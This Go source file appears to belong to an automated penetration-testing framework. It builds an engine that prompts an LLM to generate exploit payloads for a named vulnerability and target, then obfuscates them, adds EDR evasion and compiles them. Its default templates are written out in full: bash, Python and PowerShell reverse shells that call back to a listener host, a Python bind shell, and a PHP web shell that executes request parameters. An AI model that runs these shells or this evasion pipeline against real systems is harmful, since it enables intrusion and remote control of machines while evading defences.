package payloads

import (
	"bytes"
	"context"
	"database/sql"
	"fmt"
	"strings"
	"text/template"
	"time"

	"github.com/vxcontrol/pentagi/backend/pkg/models"
	"github.com/vxcontrol/pentagi/backend/pkg/payloads/prompts"
	"github.com/google/uuid"
)

// LLMClient defines the interface for LLM interactions
type LLMClient interface {
	Generate(ctx context.Context, prompt string, options ...LLMOption) (string, error)
	GenerateStructured(ctx context.Context, prompt string, output interface{}, options ...LLMOption) error
}

// LLMOption represents options for LLM generation
type LLMOption func(*llmConfig)

type llmConfig struct {
	temperature float64
	maxTokens   int
	model       string
}

// WithTemperature sets the temperature for LLM generation
func WithTemperature(temp float64) LLMOption {
	return func(c *llmConfig) {
		c.temperature = temp
	}
}

// WithMaxTokens sets the max tokens for LLM generation
func WithMaxTokens(tokens int) LLMOption {
	return func(c *llmConfig) {
		c.maxTokens = tokens
	}
}

// WithModel sets the model for LLM generation
func WithModel(model string) LLMOption {
	return func(c *llmConfig) {
		c.model = model
	}
}

// Compiler defines the interface for payload compilation
type Compiler interface {
	Compile(ctx context.Context, code string, target models.Target) (string, error)
	IsSupported(language models.Language) bool
}

// Obfuscator defines the interface for code obfuscation
type Obfuscator interface {
	Obfuscate(code string, level models.ObfuscationLevel, target models.Target) (string, error)
	AddEvasion(code string, techniques []models.EvasionTag, edrType string) (string, error)
}

// Validator defines the interface for payload validation
type Validator interface {
	Validate(ctx context.Context, payload *models.Payload) error
	TestInSandbox(ctx context.Context, payload *models.Payload, profile string) (*models.SandboxTest, error)
}

// TemplateProvider defines the interface for template management
type TemplateProvider interface {
	GetTemplate(name string) (*models.PayloadTemplate, error)
	GetTemplateByType(payloadType models.PayloadType, language models.Language, targetOS models.TargetOS) (*models.PayloadTemplate, error)
	ListTemplates(filters TemplateFilters) ([]*models.PayloadTemplate, error)
}

// TemplateFilters represents filters for template queries
type TemplateFilters struct {
	PayloadType models.PayloadType
	Language    models.Language
	TargetOS    models.TargetOS
	IsActive    *bool
	Tags        []string
}

// Generator is the main payload generation engine
type Generator struct {
	db              *sql.DB
	llmClient       LLMClient
	compiler        Compiler
	obfuscator      Obfuscator
	validator       Validator
	templateProvider TemplateProvider
}

// GeneratorConfig contains configuration for the generator
type GeneratorConfig struct {
	DB               *sql.DB
	LLMClient        LLMClient
	Compiler         Compiler
	Obfuscator       Obfuscator
	Validator        Validator
	TemplateProvider TemplateProvider
}

// NewGenerator creates a new payload generator
func NewGenerator(cfg GeneratorConfig) (*Generator, error) {
	if cfg.DB == nil {
		return nil, fmt.Errorf("database connection is required")
	}
	if cfg.LLMClient == nil {
		return nil, fmt.Errorf("LLM client is required")
	}
	if cfg.TemplateProvider == nil {
		return nil, fmt.Errorf("template provider is required")
	}

	return &Generator{
		db:               cfg.DB,
		llmClient:        cfg.LLMClient,
		compiler:         cfg.Compiler,
		obfuscator:       cfg.Obfuscator,
		validator:        cfg.Validator,
		templateProvider: cfg.TemplateProvider,
	}, nil
}

// GenerateRequest contains parameters for payload generation
type GenerateRequest struct {
	Vulnerability       models.Vulnerability
	Target              models.Target
	PayloadType         models.PayloadType
	Language            models.Language
	ObfuscationLevel    models.ObfuscationLevel
	ListenerHost        string
	ListenerPort        int
	Protocol            models.Protocol
	C2Framework         models.C2Framework
	NeedsBinary         bool
	EvasionRequirements []models.EvasionTag
	Metadata            models.PayloadMetadata
	FlowID              int
	SubTaskID           *string
	CreatedBy           *string
	Justification       string
	EnableAI            bool
	AIPrompt            string
	MaxGenerationAttempts int
}

// Target represents the target system information
type Target struct {
	ID         string            `json:"id"`
	IP         string            `json:"ip"`
	Hostname   string            `json:"hostname"`
	OS         models.TargetOS   `json:"os"`
	Arch       models.TargetArch `json:"arch"`
	EDRType    string            `json:"edr_type"`
	Services   []TargetService   `json:"services"`
	Attributes map[string]string `json:"attributes"`
}

// TargetService represents a service running on the target
type TargetService struct {
	Name    string `json:"name"`
	Version string `json:"version"`
	Port    int    `json:"port"`
}

// Vulnerability represents a discovered vulnerability
type Vulnerability struct {
	ID          string  `json:"id"`
	CVE         string  `json:"cve"`
	CVSS        float64 `json:"cvss"`
	Title       string  `json:"title"`
	Description string  `json:"description"`
	Exploitable bool    `json:"exploitable"`
	References  []string `json:"references"`
	Metadata    map[string]interface{} `json:"metadata"`
}

// Generate creates a new payload based on the request
func (g *Generator) Generate(ctx context.Context, req GenerateRequest) (*models.Payload, error) {
	// Create initial payload record
	payload := &models.Payload{
		ID:                       uuid.New().String(),
		FlowID:                   req.FlowID,
		SubTaskID:                req.SubTaskID,
		CreatedBy:                req.CreatedBy,
		VulnerabilityID:          req.Vulnerability.CVE,
		CVEScore:                 req.Vulnerability.CVSS,
		VulnerabilityDescription: req.Vulnerability.Description,
		PayloadType:              req.PayloadType,
		Status:                   models.PayloadStatusGenerating,
		Language:                 req.Language,
		ObfuscationLevel:         req.ObfuscationLevel,
		TargetOS:                 req.Target.OS,
		TargetArch:               req.Target.Arch,
		TargetIP:                 req.Target.IP,
		TargetHostname:           req.Target.Hostname,
		EDRType:                  req.Target.EDRType,
		ListenerHost:             req.ListenerHost,
		ListenerPort:             req.ListenerPort,
		Protocol:                 req.Protocol,
		C2Framework:              req.C2Framework,
		EvasionTags:              req.EvasionRequirements,
		Metadata:                 req.Metadata,
		CreatedAt:                time.Now(),
		UpdatedAt:                time.Now(),
	}

	// Determine risk level
	payload.RiskLevel = g.calculateRiskLevel(req)

	// Save initial record
	if err := g.savePayload(ctx, payload); err != nil {
		return nil, fmt.Errorf("failed to save initial payload record: %w", err)
	}

	// Select appropriate template
	template, err := g.selectTemplate(req)
	if err != nil {
		payload.Status = models.PayloadStatusFailed
		g.updatePayloadStatus(ctx, payload.ID, payload.Status, err.Error())
		return nil, fmt.Errorf("template selection failed: %w", err)
	}

	maxAttempts := req.MaxGenerationAttempts
	if maxAttempts < 1 {
		maxAttempts = 1
	}
	if maxAttempts > 5 {
		maxAttempts = 5
	}
	if !req.EnableAI {
		maxAttempts = 1
	}

	var lastErr error
	for attempt := 1; attempt <= maxAttempts; attempt++ {
		code, genErr := g.generateCode(ctx, req, template, attempt, lastErr)
		if genErr != nil {
			lastErr = fmt.Errorf("generation attempt %d failed: %w", attempt, genErr)
			continue
		}

		payload.Code = code
		payload.ObfuscatedCode = ""
		payload.CompiledPath = ""
		payload.Status = models.PayloadStatusGenerated
		payload.GeneratedAt = func() *time.Time { t := time.Now(); return &t }()

		if req.ObfuscationLevel != models.ObfuscationNone && g.obfuscator != nil {
			payload.Status = models.PayloadStatusObfuscating
			g.updatePayloadStatus(ctx, payload.ID, payload.Status, "")

			obfuscatedCode, obfErr := g.obfuscator.Obfuscate(payload.Code, req.ObfuscationLevel, req.Target)
			if obfErr != nil {
				lastErr = fmt.Errorf("obfuscation attempt %d failed: %w", attempt, obfErr)
				continue
			}

			if len(req.EvasionRequirements) > 0 {
				obfuscatedCode, obfErr = g.obfuscator.AddEvasion(obfuscatedCode, req.EvasionRequirements, req.Target.EDRType)
				if obfErr != nil {
					fmt.Printf("Warning: evasion technique application failed: %v\n", obfErr)
				}
			}

			payload.ObfuscatedCode = obfuscatedCode
		}

		if req.NeedsBinary && g.compiler != nil {
			payload.Status = models.PayloadStatusCompiling
			g.updatePayloadStatus(ctx, payload.ID, payload.Status, "")

			codeToCompile := payload.ObfuscatedCode
			if codeToCompile == "" {
				codeToCompile = payload.Code
			}

			compiledPath, compErr := g.compiler.Compile(ctx, codeToCompile, req.Target)
			if compErr != nil {
				lastErr = fmt.Errorf("compilation attempt %d failed: %w", attempt, compErr)
				continue
			}

			payload.CompiledPath = compiledPath
		}

		lastErr = nil
		break
	}

	if lastErr != nil {
		payload.Status = models.PayloadStatusFailed
		g.updatePayloadStatus(ctx, payload.ID, payload.Status, lastErr.Error())
		return nil, lastErr
	}

	// Finalize
	payload.Status = models.PayloadStatusReady
	payload.UpdatedAt = time.Now()

	if err := g.updatePayload(ctx, payload); err != nil {
		return nil, fmt.Errorf("failed to update payload: %w", err)
	}

	return payload, nil
}

// GenerateAsync generates a payload asynchronously
func (g *Generator) GenerateAsync(ctx context.Context, req GenerateRequest) (string, error) {
	// Create initial record to get ID
	payload := &models.Payload{
		ID:              uuid.New().String(),
		FlowID:          req.FlowID,
		SubTaskID:       req.SubTaskID,
		CreatedBy:       req.CreatedBy,
		VulnerabilityID: req.Vulnerability.CVE,
		PayloadType:     req.PayloadType,
		Status:          models.PayloadStatusPending,
		CreatedAt:       time.Now(),
		UpdatedAt:       time.Now(),
	}

	if err := g.savePayload(ctx, payload); err != nil {
		return "", fmt.Errorf("failed to save initial payload record: %w", err)
	}

	// Start generation in background
	go func() {
		bgCtx := context.Background()
		_, err := g.Generate(bgCtx, req)
		if err != nil {
			fmt.Printf("Async payload generation failed for %s: %v\n", payload.ID, err)
		}
	}()

	return payload.ID, nil
}

// selectTemplate chooses the best template for the request
func (g *Generator) selectTemplate(req GenerateRequest) (*models.PayloadTemplate, error) {
	// Try to find exact match
	filters := TemplateFilters{
		PayloadType: req.PayloadType,
		Language:    req.Language,
		TargetOS:    req.Target.OS,
		IsActive:    func() *bool { b := true; return &b }(),
	}

	templates, err := g.templateProvider.ListTemplates(filters)
	if err != nil {
		return nil, fmt.Errorf("failed to list templates: %w", err)
	}

	if len(templates) > 0 {
		return templates[0], nil
	}

	// Try without OS filter
	filters.TargetOS = ""
	templates, err = g.templateProvider.ListTemplates(filters)
	if err != nil {
		return nil, fmt.Errorf("failed to list templates: %w", err)
	}

	if len(templates) > 0 {
		return templates[0], nil
	}

	// Try without language filter
	filters.Language = ""
	templates, err = g.templateProvider.ListTemplates(filters)
	if err != nil {
		return nil, fmt.Errorf("failed to list templates: %w", err)
	}

	if len(templates) > 0 {
		return templates[0], nil
	}

	// Return default template
	return g.getDefaultTemplate(req.PayloadType, req.Language, req.Target.OS)
}

// getDefaultTemplate returns a built-in default template
func (g *Generator) getDefaultTemplate(payloadType models.PayloadType, language models.Language, targetOS models.TargetOS) (*models.PayloadTemplate, error) {
	// Return appropriate default based on type
	switch payloadType {
	case models.PayloadTypeReverseShell:
		return g.getDefaultReverseShellTemplate(language, targetOS)
	case models.PayloadTypeBindShell:
		return g.getDefaultBindShellTemplate(language, targetOS)
	case models.PayloadTypeWebShell:
		return g.getDefaultWebShellTemplate(language)
	case models.PayloadTypeCmdExecution:
		return g.getDefaultCmdExecutionTemplate(language, targetOS)
	default:
		return g.getDefaultReverseShellTemplate(language, targetOS)
	}
}

// generateWithLLM generates payload code using LLM
func (g *Generator) generateWithLLM(ctx context.Context, req GenerateRequest, tmpl *models.PayloadTemplate, attempt int, lastErr error) (string, error) {
	// Build prompt
	promptData := PromptData{
		Template:      tmpl,
		Vulnerability: req.Vulnerability,
		Target:        req.Target,
		Request:       req,
		Attempt:       attempt,
	}
	if lastErr != nil {
		promptData.LastError = lastErr.Error()
	}

	prompt, err := BuildGenerationPrompt(promptData)
	if err != nil {
		return "", fmt.Errorf("failed to build prompt: %w", err)
	}

	// Call LLM
	code, err := g.llmClient.Generate(ctx, prompt,
		WithTemperature(0.3),
		WithMaxTokens(4000),
	)
	if err != nil {
		return "", fmt.Errorf("LLM call failed: %w", err)
	}

	// Clean up the response
	code = g.cleanGeneratedCode(code, req.Language)

	return code, nil
}

func (g *Generator) generateCode(ctx context.Context, req GenerateRequest, tmpl *models.PayloadTemplate, attempt int, lastErr error) (string, error) {
	if !req.EnableAI {
		return g.renderTemplateCode(tmpl.TemplateCode, req)
	}
	return g.generateWithLLM(ctx, req, tmpl, attempt, lastErr)
}

func (g *Generator) renderTemplateCode(templateCode string, req GenerateRequest) (string, error) {
	tmpl, err := template.New("payload_template").Parse(templateCode)
	if err != nil {
		return "", fmt.Errorf("failed to parse template code: %w", err)
	}

	var buf bytes.Buffer
	if err := tmpl.Execute(&buf, map[string]interface{}{
		"ListenerHost": req.ListenerHost,
		"ListenerPort": req.ListenerPort,
		"Protocol":     req.Protocol,
		"Target":       req.Target,
		"Vulnerability": req.Vulnerability,
		"Request":      req,
	}); err != nil {
		return "", fmt.Errorf("failed to execute template code: %w", err)
	}

	return strings.TrimSpace(buf.String()), nil
}

// cleanGeneratedCode removes markdown formatting and cleans the code
func (g *Generator) cleanGeneratedCode(code string, language models.Language) string {
	// Remove markdown code blocks
	code = strings.TrimSpace(code)
	
	// Remove ```language and ``` markers
	if strings.HasPrefix(code, "```") {
		lines := strings.Split(code, "\n")
		if len(lines) > 2 {
			// Remove first line (```language)
			lines = lines[1:]
			// Remove last line if it's ```
			if strings.TrimSpace(lines[len(lines)-1]) == "```" {
				lines = lines[:len(lines)-1]
			}
			code = strings.Join(lines, "\n")
		}
	}

	// Remove common LLM artifacts
	code = strings.TrimPrefix(code, "```")
	code = strings.TrimSuffix(code, "```")
	code = strings.TrimSpace(code)

	return code
}

// calculateRiskLevel determines the risk level based on request parameters
func (g *Generator) calculateRiskLevel(req GenerateRequest) models.RiskLevel {
	cvss := req.Vulnerability.CVSS

	// Critical: CVSS > 9.0 or worm payloads
	if cvss > 9.0 || req.PayloadType == models.PayloadTypeWorm {
		return models.RiskLevelCritical
	}

	// High: CVSS > 7.0 or memory injection
	if cvss > 7.0 || req.PayloadType == models.PayloadTypeMemoryInjection {
		return models.RiskLevelHigh
	}

	// Medium: CVSS > 4.0 or advanced obfuscation
	if cvss > 4.0 || req.ObfuscationLevel == models.ObfuscationAdvanced {
		return models.RiskLevelMedium
	}

	return models.RiskLevelLow
}

// savePayload saves a new payload to the database
func (g *Generator) savePayload(ctx context.Context, payload *models.Payload) error {
	query := `
		INSERT INTO payloads (
			id, flow_id, subtask_id, created_by, vulnerability_id, cve_score,
			vulnerability_description, payload_type, status, risk_level, language,
			code, obfuscated_code, compiled_path, obfuscation_level, target_os,
			target_arch, target_ip, target_hostname, evasion_tags, edr_type,
			listener_host, listener_port, protocol, c2_framework, c2_listener_id,
			implant_id, success_rate, tested, test_results, detection_rate,
			metadata, created_at, updated_at
		) VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $12, $13, $14, $15,
			$16, $17, $18, $19, $20, $21, $22, $23, $24, $25, $26, $27, $28, $29, $30,
			$31, $32, $33, $34)
	`

	_, err := g.db.ExecContext(ctx, query,
		payload.ID, payload.FlowID, payload.SubTaskID, payload.CreatedBy,
		payload.VulnerabilityID, payload.CVEScore, payload.VulnerabilityDescription,
		payload.PayloadType, payload.Status, payload.RiskLevel, payload.Language,
		payload.Code, payload.ObfuscatedCode, payload.CompiledPath,
		payload.ObfuscationLevel, payload.TargetOS, payload.TargetArch,
		payload.TargetIP, payload.TargetHostname, payload.EvasionTags,
		payload.EDRType, payload.ListenerHost, payload.ListenerPort,
		payload.Protocol, payload.C2Framework, payload.C2ListenerID,
		payload.ImplantID, payload.SuccessRate, payload.Tested,
		payload.TestResults, payload.DetectionRate, payload.Metadata,
		payload.CreatedAt, payload.UpdatedAt,
	)

	return err
}

// updatePayload updates an existing payload
func (g *Generator) updatePayload(ctx context.Context, payload *models.Payload) error {
	query := `
		UPDATE payloads SET
			status = $1, code = $2, obfuscated_code = $3, compiled_path = $4,
			updated_at = $5, generated_at = $6, risk_level = $7, success_rate = $8
		WHERE id = $9
	`

	_, err := g.db.ExecContext(ctx, query,
		payload.Status, payload.Code, payload.ObfuscatedCode,
		payload.CompiledPath, payload.UpdatedAt, payload.GeneratedAt,
		payload.RiskLevel, payload.SuccessRate, payload.ID,
	)

	return err
}

// updatePayloadStatus updates only the status and error message
func (g *Generator) updatePayloadStatus(ctx context.Context, payloadID string, status models.PayloadStatus, errorMsg string) error {
	query := `UPDATE payloads SET status = $1, updated_at = $2 WHERE id = $3`
	_, err := g.db.ExecContext(ctx, query, status, time.Now(), payloadID)
	return err
}

// GetPayload retrieves a payload by ID
func (g *Generator) GetPayload(ctx context.Context, id string) (*models.Payload, error) {
	query := `
		SELECT id, flow_id, subtask_id, created_by, vulnerability_id, cve_score,
			vulnerability_description, payload_type, status, risk_level, language,
			code, obfuscated_code, compiled_path, obfuscation_level, target_os,
			target_arch, target_ip, target_hostname, evasion_tags, edr_type,
			listener_host, listener_port, protocol, c2_framework, c2_listener_id,
			implant_id, success_rate, tested, test_results, detection_rate,
			metadata, created_at, updated_at, generated_at, tested_at
		FROM payloads WHERE id = $1
	`

	payload := &models.Payload{}
	err := g.db.QueryRowContext(ctx, query, id).Scan(
		&payload.ID, &payload.FlowID, &payload.SubTaskID, &payload.CreatedBy,
		&payload.VulnerabilityID, &payload.CVEScore, &payload.VulnerabilityDescription,
		&payload.PayloadType, &payload.Status, &payload.RiskLevel, &payload.Language,
		&payload.Code, &payload.ObfuscatedCode, &payload.CompiledPath,
		&payload.ObfuscationLevel, &payload.TargetOS, &payload.TargetArch,
		&payload.TargetIP, &payload.TargetHostname, &payload.EvasionTags,
		&payload.EDRType, &payload.ListenerHost, &payload.ListenerPort,
		&payload.Protocol, &payload.C2Framework, &payload.C2ListenerID,
		&payload.ImplantID, &payload.SuccessRate, &payload.Tested,
		&payload.TestResults, &payload.DetectionRate, &payload.Metadata,
		&payload.CreatedAt, &payload.UpdatedAt, &payload.GeneratedAt, &payload.TestedAt,
	)

	if err != nil {
		return nil, fmt.Errorf("failed to get payload: %w", err)
	}

	return payload, nil
}

// ListPayloads retrieves payloads with optional filters
func (g *Generator) ListPayloads(ctx context.Context, flowID *int, vulnerabilityID string, payloadType models.PayloadType) ([]*models.Payload, error) {
	query := `
		SELECT id, flow_id, subtask_id, created_by, vulnerability_id, cve_score,
			vulnerability_description, payload_type, status, risk_level, language,
			code, obfuscated_code, compiled_path, obfuscation_level, target_os,
			target_arch, target_ip, target_hostname, evasion_tags, edr_type,
			listener_host, listener_port, protocol, c2_framework, c2_listener_id,
			implant_id, success_rate, tested, test_results, detection_rate,
			metadata, created_at, updated_at, generated_at, tested_at
		FROM payloads WHERE 1=1
	`
	var args []interface{}
	argIdx := 1

	if flowID != nil {
		query += fmt.Sprintf(" AND flow_id = $%d", argIdx)
		args = append(args, *flowID)
		argIdx++
	}

	if vulnerabilityID != "" {
		query += fmt.Sprintf(" AND vulnerability_id = $%d", argIdx)
		args = append(args, vulnerabilityID)
		argIdx++
	}

	if payloadType != "" {
		query += fmt.Sprintf(" AND payload_type = $%d", argIdx)
		args = append(args, payloadType)
		argIdx++
	}

	query += " ORDER BY created_at DESC"

	rows, err := g.db.QueryContext(ctx, query, args...)
	if err != nil {
		return nil, fmt.Errorf("failed to list payloads: %w", err)
	}
	defer rows.Close()

	var payloads []*models.Payload
	for rows.Next() {
		payload := &models.Payload{}
		err := rows.Scan(
			&payload.ID, &payload.FlowID, &payload.SubTaskID, &payload.CreatedBy,
			&payload.VulnerabilityID, &payload.CVEScore, &payload.VulnerabilityDescription,
			&payload.PayloadType, &payload.Status, &payload.RiskLevel, &payload.Language,
			&payload.Code, &payload.ObfuscatedCode, &payload.CompiledPath,
			&payload.ObfuscationLevel, &payload.TargetOS, &payload.TargetArch,
			&payload.TargetIP, &payload.TargetHostname, &payload.EvasionTags,
			&payload.EDRType, &payload.ListenerHost, &payload.ListenerPort,
			&payload.Protocol, &payload.C2Framework, &payload.C2ListenerID,
			&payload.ImplantID, &payload.SuccessRate, &payload.Tested,
			&payload.TestResults, &payload.DetectionRate, &payload.Metadata,
			&payload.CreatedAt, &payload.UpdatedAt, &payload.GeneratedAt, &payload.TestedAt,
		)
		if err != nil {
			return nil, fmt.Errorf("failed to scan payload: %w", err)
		}
		payloads = append(payloads, payload)
	}

	return payloads, rows.Err()
}

// PromptData contains data for prompt generation
type PromptData struct {
	Template      *models.PayloadTemplate
	Vulnerability Vulnerability
	Target        Target
	Request       GenerateRequest
	Attempt       int
	LastError     string
}

// BuildGenerationPrompt builds the LLM prompt for payload generation
func BuildGenerationPrompt(data PromptData) (string, error) {
	tmpl, err := template.New("payload_generation").Parse(prompts.PayloadGenerationPrompt)
	if err != nil {
		return "", fmt.Errorf("failed to parse prompt template: %w", err)
	}

	var buf bytes.Buffer
	if err := tmpl.Execute(&buf, data); err != nil {
		return "", fmt.Errorf("failed to execute prompt template: %w", err)
	}

	prompt := buf.String()

	if strings.TrimSpace(data.Request.AIPrompt) != "" {
		prompt += "\n\nADDITIONAL OPERATOR INSTRUCTIONS:\n" + strings.TrimSpace(data.Request.AIPrompt)
	}

	if data.Attempt > 1 && strings.TrimSpace(data.LastError) != "" {
		prompt += fmt.Sprintf("\n\nPREVIOUS ATTEMPT %d FAILED:\n%s\n\nRegenerate a corrected payload addressing this failure exactly.", data.Attempt-1, data.LastError)
	}

	return prompt, nil
}

// Default template getters
func (g *Generator) getDefaultReverseShellTemplate(language models.Language, targetOS models.TargetOS) (*models.PayloadTemplate, error) {
	// These would normally come from the database
	// Return a basic template based on language
	switch language {
	case models.LanguageBash:
		return &models.PayloadTemplate{
			Name:         "bash_reverse_shell",
			Description:  "Bash reverse shell using /dev/tcp",
			PayloadType:  models.PayloadTypeReverseShell,
			Language:     models.LanguageBash,
			TemplateCode: "#!/bin/bash\nLHOST=\"{{.ListenerHost}}\"\nLPORT={{.ListenerPort}}\n/bin/bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1",
			Variables:    []string{"ListenerHost", "ListenerPort"},
			SupportedOS:  []models.TargetOS{models.TargetOSLinux},
		}, nil
	case models.LanguagePython:
		return &models.PayloadTemplate{
			Name:         "python_reverse_shell",
			Description:  "Python reverse shell",
			PayloadType:  models.PayloadTypeReverseShell,
			Language:     models.LanguagePython,
			TemplateCode: "#!/usr/bin/env python3\nimport socket,subprocess,os\ns=socket.socket()\ns.connect(('{{.ListenerHost}}',{{.ListenerPort}}))\nos.dup2(s.fileno(),0)\nos.dup2(s.fileno(),1)\nos.dup2(s.fileno(),2)\nsubprocess.call(['/bin/sh','-i'])",
			Variables:    []string{"ListenerHost", "ListenerPort"},
			SupportedOS:  []models.TargetOS{models.TargetOSLinux, models.TargetOSDarwin, models.TargetOSWindows},
		}, nil
	case models.LanguagePowerShell:
		return &models.PayloadTemplate{
			Name:         "powershell_reverse_shell",
			Description:  "PowerShell reverse shell",
			PayloadType:  models.PayloadTypeReverseShell,
			Language:     models.LanguagePowerShell,
			TemplateCode: "$client = New-Object System.Net.Sockets.TCPClient('{{.ListenerHost}}',{{.ListenerPort}});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()",
			Variables:    []string{"ListenerHost", "ListenerPort"},
			SupportedOS:  []models.TargetOS{models.TargetOSWindows},
		}, nil
	default:
		return &models.PayloadTemplate{
			Name:         "generic_reverse_shell",
			Description:  "Generic reverse shell template",
			PayloadType:  models.PayloadTypeReverseShell,
			Language:     models.LanguagePython,
			TemplateCode: "#!/usr/bin/env python3\nimport socket,subprocess,os\ns=socket.socket()\ns.connect(('{{.ListenerHost}}',{{.ListenerPort}}))\nos.dup2(s.fileno(),0)\nos.dup2(s.fileno(),1)\nos.dup2(s.fileno(),2)\nsubprocess.call(['/bin/sh','-i'])",
			Variables:    []string{"ListenerHost", "ListenerPort"},
			SupportedOS:  []models.TargetOS{models.TargetOSLinux, models.TargetOSDarwin},
		}, nil
	}
}

func (g *Generator) getDefaultBindShellTemplate(language models.Language, targetOS models.TargetOS) (*models.PayloadTemplate, error) {
	return &models.PayloadTemplate{
		Name:         "python_bind_shell",
		Description:  "Python bind shell",
		PayloadType:  models.PayloadTypeBindShell,
		Language:     models.LanguagePython,
		TemplateCode: "#!/usr/bin/env python3\nimport socket,subprocess,os\ns=socket.socket()\ns.bind(('0.0.0.0',{{.ListenerPort}}))\ns.listen(1)\nc,addr=s.accept()\nos.dup2(c.fileno(),0)\nos.dup2(c.fileno(),1)\nos.dup2(c.fileno(),2)\nsubprocess.call(['/bin/sh','-i'])",
		Variables:    []string{"ListenerPort"},
		SupportedOS:  []models.TargetOS{models.TargetOSLinux, models.TargetOSDarwin},
	}, nil
}

func (g *Generator) getDefaultWebShellTemplate(language models.Language) (*models.PayloadTemplate, error) {
	return &models.PayloadTemplate{
		Name:         "php_web_shell",
		Description:  "PHP web shell",
		PayloadType:  models.PayloadTypeWebShell,
		Language:     models.LanguagePHP,
		TemplateCode: "<?php if(isset($_REQUEST['cmd'])){ echo '<pre>'; system($_REQUEST['cmd']); echo '</pre>'; } ?>",
		Variables:    []string{},
		SupportedOS:  []models.TargetOS{models.TargetOSLinux, models.TargetOSWindows},
	}, nil
}

func (g *Generator) getDefaultCmdExecutionTemplate(language models.Language, targetOS models.TargetOS) (*models.PayloadTemplate, error) {
	return &models.PayloadTemplate{
		Name:         "cmd_execution",
		Description:  "Command execution payload",
		PayloadType:  models.PayloadTypeCmdExecution,
		Language:     models.LanguagePython,
		TemplateCode: "#!/usr/bin/env python3\nimport subprocess\ncmd = '{{.Command}}'\nresult = subprocess.run(cmd, shell=True, capture_output=True, text=True)\nprint(result.stdout)",
		Variables:    []string{"Command"},
		SupportedOS:  []models.TargetOS{models.TargetOSLinux, models.TargetOSDarwin, models.TargetOSWindows},
	}, nil
}
